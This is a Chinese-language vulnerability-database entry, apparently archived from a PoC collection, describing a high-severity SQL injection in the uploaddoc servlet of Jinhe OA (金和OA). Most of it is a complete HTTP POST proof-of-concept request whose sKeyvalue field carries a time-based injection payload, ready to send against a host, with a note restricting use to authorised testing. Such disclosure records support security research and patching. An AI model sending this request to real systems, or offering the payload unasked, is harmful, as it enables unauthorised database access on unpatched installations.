---
title: 金和OA uploaddoc SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2021-09-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-2815.html
biupoc_url: https://poc.biu.life/ti/5CHtwlVvb0HgnoNFQ4V_DIMNqXkTjEK5ZP4CQq6dMXNcI7poVqP9WYyBoNgoV2NRWQr36AfINA7hess
references:
- https://www.ddpoc.com/DVB-2021-2815.html
---

# 金和OA uploaddoc SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5CHtwlVvb0HgnoNFQ4V_DIMNqXkTjEK5ZP4CQq6dMXNcI7poVqP9WYyBoNgoV2NRWQr36AfINA7hess) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2021-09-22
- **PoC 状态**：Public

## 描述

金和网络是专业信息化服务商,为城市监管部门提供了互联网+监管解决方案,为企事业单位提供组织协同OA系统开发平台,电子政务一体化平台,智慧电商平台等服务。旗下金和OA系统存在SQL注入漏洞，攻击者可通过该漏洞获取数据库权限。

## PoC

```http
POST /jc6/servlet/uploaddoc HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 50
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:54.0) Gecko/20100101 Firefox/54.0

key=readimage&sKeyvalue=1';WAITFOR DELAY '0:0:3'--
```

独立文件：[`pocs/2021/2021_金和oa-uploaddoc-sql注入漏洞.http`](../../pocs/2021/2021_金和oa-uploaddoc-sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-2815.html
